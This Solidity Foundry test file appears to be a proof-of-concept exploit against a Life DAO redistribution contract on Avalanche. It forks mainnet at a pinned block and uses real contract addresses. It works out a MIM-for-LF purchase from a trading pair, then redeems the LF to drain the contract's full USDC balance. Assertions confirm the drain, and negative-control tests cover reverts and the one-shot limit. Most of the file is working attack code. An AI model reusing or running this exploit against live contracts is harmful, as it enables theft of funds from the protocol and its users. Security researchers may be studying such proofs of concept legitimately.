// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function owner() external view returns (address);
}

interface IUniV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface ILifeRedistribution {
    function RFV() external view returns (uint256);
    function swap(uint256 amount) external;
}

interface ITJFactory {
    function getPair(address, address) external view returns (address);
}

contract LifeDaoDrainTest is Test {
    IERC20 constant MIM = IERC20(0x130966628846BFd36ff31a822705796e8cb8C18D);
    IERC20 constant LF = IERC20(0x5684a087C739A2e845F4AaAaBf4FBd261edc2bE8);
    IERC20 constant USDC = IERC20(0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664);
    IERC20 constant NLF = IERC20(0x9D000eA13463cC21a59775FBA4C92d7e02e2a0a6);
    IUniV2Pair constant PAIR = IUniV2Pair(0xd7cDC2e47aB29a6b651704e39374Bb9857F02e02);
    ILifeRedistribution constant REDIST =
        ILifeRedistribution(0x921E40DbFdA4B3C7339f6F7D197e2C021160eC8b);
    IERC20 constant USDC_V2_TARGET = IERC20(0xC432EEc308E35382C580Dd930a5d629f3Da12552);
    ITJFactory constant TJ_FACTORY = ITJFactory(0x9Ad6C38BE94206cA50bb0d90783181662f0Cfa10);
    address constant WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;

    function setUp() public {
        uint256 pin = vm.envOr("PIN_BLOCK", uint256(103874586));
        vm.createSelectFork(vm.envOr("RPC_URL", string("https://avalanche-c-chain-rpc.publicnode.com")), pin);
    }

    function _plan() internal view returns (uint256 usdcBal, uint256 rfv, uint256 lfOut, uint256 mimIn) {
        usdcBal = USDC.balanceOf(address(REDIST));
        rfv = REDIST.RFV();
        lfOut = (usdcBal * 100000) / rfv;
        while ((lfOut + 1) * rfv / 100000 <= usdcBal) lfOut++;
        while (lfOut * rfv / 100000 > usdcBal) lfOut--;
        (uint112 rMim, uint112 rLf,) = PAIR.getReserves();
        uint256 num = uint256(rMim) * lfOut * 1000;
        uint256 den = (uint256(rLf) - lfOut) * 997;
        mimIn = (num + den - 1) / den;
    }

    function test_live_state_reconciles_pin_and_siblings() public {
        uint256 usdcBal = USDC.balanceOf(address(REDIST));
        uint256 rfv = REDIST.RFV();
        (uint112 rMim, uint112 rLf,) = PAIR.getReserves();
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("usdc_balance_redist", usdcBal);
        emit log_named_uint("rfv", rfv);
        emit log_named_uint("lf_totalSupply", LF.totalSupply());
        emit log_named_uint("lf_bal_redist", LF.balanceOf(address(REDIST)));
        emit log_named_uint("pair_reserve_mim", uint256(rMim));
        emit log_named_uint("pair_reserve_lf", uint256(rLf));
        emit log_named_uint("nlf_totalSupply", NLF.totalSupply());
        emit log_named_uint("usdc_v2_balance", USDC.balanceOf(address(USDC_V2_TARGET)));
        emit log_named_uint("v2_nlf_pair_mim", uint256(uint160(TJ_FACTORY.getPair(address(NLF), address(MIM)))));
        emit log_named_uint("v2_nlf_pair_usdc", uint256(uint160(TJ_FACTORY.getPair(address(NLF), address(USDC)))));
        emit log_named_uint("v2_nlf_pair_wavax", uint256(uint160(TJ_FACTORY.getPair(address(NLF), WAVAX))));
        assertEq(usdcBal, 195145);
        assertEq(rfv, 558);
        assertEq(uint256(rMim), 59154789061850475393);
        assertEq(uint256(rLf), 722623268153);
        assertEq(LF.totalSupply(), 911239115530334);
        assertEq(NLF.totalSupply(), 132898100000000);
        assertEq(USDC.balanceOf(address(USDC_V2_TARGET)), 694063706358);
        assertEq(TJ_FACTORY.getPair(address(NLF), address(MIM)), address(0));
        assertEq(TJ_FACTORY.getPair(address(NLF), address(USDC)), address(0));
        assertEq(TJ_FACTORY.getPair(address(NLF), WAVAX), address(0));
    }

    function test_exploit_at_fresh_pin() public {
        (uint256 usdcBal, uint256 rfv, uint256 lfOut, uint256 mimIn) = _plan();
        address attacker = address(0xA11CE);
        deal(address(MIM), attacker, 1e18);
        emit log_named_uint("usdc_before", usdcBal);
        emit log_named_uint("rfv", rfv);
        emit log_named_uint("lfOut", lfOut);
        emit log_named_uint("mimIn", mimIn);

        uint256 mimBefore = MIM.balanceOf(attacker);
        uint256 usdcBefore = USDC.balanceOf(attacker);
        vm.startPrank(attacker);
        uint256 gSeq = gasleft();
        MIM.transfer(address(PAIR), mimIn);
        PAIR.swap(0, lfOut, attacker, "");
        LF.approve(address(REDIST), lfOut);
        uint256 g = gasleft();
        REDIST.swap(lfOut);
        uint256 used = g - gasleft();
        uint256 seqUsed = gSeq - gasleft();
        vm.stopPrank();

        emit log_named_uint("mim_spent", mimBefore - MIM.balanceOf(attacker));
        emit log_named_uint("usdc_received", USDC.balanceOf(attacker) - usdcBefore);
        emit log_named_uint("redist_usdc_after", USDC.balanceOf(address(REDIST)));
        emit log_named_uint("swap_call_gas", used);
        emit log_named_uint("sequence_call_gas", seqUsed);
        emit log_named_uint("lf_left_attacker", LF.balanceOf(attacker));
        assertEq(USDC.balanceOf(attacker) - usdcBefore, 195145);
        assertEq(MIM.balanceOf(attacker), mimBefore - mimIn);
        assertEq(USDC.balanceOf(address(REDIST)), 0);
        assertEq(LF.balanceOf(attacker), 0);
    }

    function test_negative_control_overdrain_reverts() public {
        (uint256 usdcBal, uint256 rfv,,) = _plan();
        uint256 tooMuch = (usdcBal + 1) * 100000 / rfv + 1;
        address attacker = address(0xA11CE);
        deal(address(LF), attacker, tooMuch);
        vm.startPrank(attacker);
        LF.approve(address(REDIST), tooMuch);
        vm.expectRevert(bytes("Please wait or contact Life DAO team"));
        REDIST.swap(tooMuch);
        vm.stopPrank();
        assertEq(USDC.balanceOf(address(REDIST)), usdcBal);
    }

    function test_negative_control_self_funded_loop_is_one_shot() public {
        // After full drain, a second redemption cannot pay: USDC balance = 0.
        (,, uint256 lfOut,) = _plan();
        address attacker = address(0xA11CE);
        deal(address(MIM), attacker, 1e18);
        vm.startPrank(attacker);
        (uint112 rMim, uint112 rLf,) = PAIR.getReserves();
        uint256 mimIn = (uint256(rMim) * lfOut * 1000 + (uint256(rLf) - lfOut) * 997 - 1) / ((uint256(rLf) - lfOut) * 997);
        MIM.transfer(address(PAIR), mimIn);
        PAIR.swap(0, lfOut, attacker, "");
        LF.approve(address(REDIST), lfOut);
        REDIST.swap(lfOut);
        uint256 attackerUsdcAfterFirst = USDC.balanceOf(attacker);
        assertEq(USDC.balanceOf(address(REDIST)), 0);
        // Second redemption with 1 wei LF computes floor(1*558/100000)=0 and pays 0 (no revert).
        uint256 moreLf = 1;
        deal(address(LF), attacker, moreLf);
        LF.approve(address(REDIST), moreLf);
        REDIST.swap(moreLf);
        assertEq(USDC.balanceOf(address(REDIST)), 0);
        assertEq(USDC.balanceOf(attacker), attackerUsdcAfterFirst, "no loop profit after drain");
        vm.stopPrank();
    }
}
